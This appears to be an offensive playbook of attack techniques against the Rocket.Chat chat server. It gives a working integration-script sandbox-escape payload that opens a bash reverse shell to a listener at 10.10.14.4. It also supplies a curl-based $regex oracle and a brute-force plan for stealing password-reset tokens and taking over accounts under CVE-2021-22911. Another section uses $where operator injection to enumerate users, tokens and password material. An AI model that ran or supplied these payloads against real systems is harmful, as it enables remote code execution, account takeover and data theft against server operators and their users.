## Rocket.Chat Integration Script Sandbox Escape (Historical)

**When to use:** Admin access to a Rocket.Chat instance that still allows custom JavaScript in integrations (legacy releases; the isolated-VM sandbox behavior is documented for current releases, so this path is normally dead). Do not use against a current release without confirming the sandbox does not block `console.log.constructor` escapes.

**Preconditions**

- Administrative access, or an account permitted to create integrations.
- A destination channel and a "Post as" user that already exist.
- Script execution enabled on the integration.
- Unpatched legacy build whose integration scripts execute in a context where `console.log.constructor` yields a real `Function` constructor. If `require`, `process.mainModule`, or `child_process` is unavailable, the sandbox differs from the historical one and this technique does not apply.

**Actions**

1. Open `Administration > Integrations > Incoming` (historically `/admin/integrations/incoming`).
2. Create an **Incoming WebHook**.
3. Set the destination channel and the "Post as" user to existing values.
4. Enable the script and paste the sandbox-escape payload in an authorized lab:

```
const require = console.log.constructor("return process.mainModule.require")()
const { exec } = require("child_process")
exec("bash -c 'bash -i >& /dev/tcp/10.10.14.4/9001 0>&1'")
```

5. Save the integration and copy the generated webhook URL.
6. Request the webhook URL to fire the integration script and confirm the listener on the callback host/port.
7. Record the exact Rocket.Chat version and deployment configuration before concluding anything about reachability; version string plus config is the deciding evidence.

## Anonymous Meteor Method Invocation via REST

**When to use:** An unauthenticated, reachable Rocket.Chat REST API, or one reachable with low-privilege access, where you need to call Meteor server methods that are exposed as anonymous REST endpoints.

**Preconditions**

- REST API reachable (e.g. `https://chat.target`).
- The target method is exposed on the anonymous endpoint `POST /api/v1/method.callAnon/<method>`; no session token required.
- The body must be JSON with a `message` field whose value is a JSON **string** holding a DDP message: `{"msg":"method","method":"<method>","params":[...]}`.

**Actions**

1. Identify Meteor methods worth calling. Known public exploit chains target `sendForgotPasswordEmail`, `getPasswordPolicy`, and `resetPassword`.
2. Build the DDP payload string, then JSON-encode it into the `message` field.
3. Send it with `curl -s -H 'Content-Type: application/json'`.
4. Observe the response: a `Meteor.Error` vs. a successful payload tells you whether the method executed and how the selector was evaluated.

Command shape:

```
curl -s -H 'Content-Type: application/json' https://chat.target/api/v1/method.callAnon/<method> \
-d '{"message":"{\"msg\":\"method\",\"method\":\"<method>\",\"params\":[{}]}"}'
```

**Decision rule**

| Observable | Meaning |
| --- | --- |
| `Meteor.Error` | Method ran; selector did not match (or input rejected) |
| Success payload, no `Meteor.Error` | Selector matched |
| HTTP error, method unknown | Method not exposed on `callAnon` in this version |

## Password Reset Token Recovery via `$regex` Oracle (CVE-2021-22911)

**When to use:** Unauthenticated Rocket.Chat where `getPasswordPolicy` passes `params.token` unsanitized into a MongoDB selector, letting you recover a password-reset token one character at a time and then reset the password.

**Preconditions**

- Vulnerable version: Rocket.Chat **3.12.1** confirmed; fixed in **3.13.2**, **3.12.4**, **3.11.4**. Treat any build at or above those versions as non-vulnerable for this technique; verify the deployed version before investing time.
- `getPasswordPolicy` must execute `Users.findOne({'services.password.reset.token': params.token})` and raise an error only when no user matched.
- An account you control (for the reset-email trigger) plus the target account's email address.

**Actions**

1. Trigger a password-reset email for the target account via `sendForgotPasswordEmail` through `method.callAnon`.
2. Confirm a reset token was issued for the target address (mailbox access or the fact that the request succeeded).
3. Probe the oracle with a `$regex` prefix and read the response: no `Meteor.Error` means a match.
4. Recover the token character by character over the 43-character token space, narrowing with anchored prefixes.
5. Call `resetPassword` with the recovered token to set a new password.
6. Verify by authenticating with the new credentials.

Oracle probe (verbatim):

```
curl -s -H 'Content-Type: application/json' https://chat.target/api/v1/method.callAnon/getPasswordPolicy \
-d '{"message":"{\"msg\":\"method\",\"method\":\"getPasswordPolicy\",\"params\":[{\"token\":{\"$regex\":\"^A\"}}]}"}'
```

**Brute-force parameterization**

| Parameter | Value |
| --- | --- |
| Token length | 43 characters |
| Prefix form | `^` + confirmed prefix + candidate character |
| Match signal | Response contains no `Meteor.Error` |
| Stop condition | 43 confirmed characters |

## Authenticated Query Filter Blocklist Bypass via `$where`

**When to use:** Authenticated access to Rocket.Chat query endpoints where request parameters are filtered by a **blocklist of field names** rather than an operator allowlist.

**Preconditions**

- Valid authenticated session (any role that can reach the endpoint).
- Target endpoint: `users.list` (or sibling endpoints using the same parameter filter).
- Filter covers field names only; top-level operators such as `$where` are not blocked.

**Actions**

1. Authenticate and capture the session token.
2. Send a `users.list` request with an injected top-level operator in place of, or alongside, the expected filter parameter.
3. Use `$where` to execute server-side JavaScript against the matched documents, returning booleans or computed values instead of being rejected by the field-name blocklist.
4. Pivot the returned data toward enumeration of accounts, tokens, or password material.

**Actions order of preference**

| Step | Action | Rationale |
| --- | --- | --- |
| 1 | Confirm filter shape | Field-name blocklist leaves operator injection open |
| 2 | Test `$where` with a benign boolean | Validate the bypass without destructive queries |
| 3 | Scale to enumeration | Read out documents of interest |

## Evidence Collection

**When to use:** Before or after any technique, when you must prove version, configuration, or reachability.

**Actions**

1. Record the Rocket.Chat version string from `Administration > General`, the footer/about page, or `GET /api/info`.
2. Record deployment configuration: whether integrations permit custom scripts, whether REST `method.callAnon` is exposed, and reverse-proxy/WAF behavior in front of `/api/v1/method.callAnon/`.
3. Keep per-technique logs: endpoint, method, DDP payload string, exact response body, and timestamp.
4. Distinguish "technique did not apply because patched" from "technique did not apply because of configuration" — the version string and config snapshot are the only way to tell them apart.
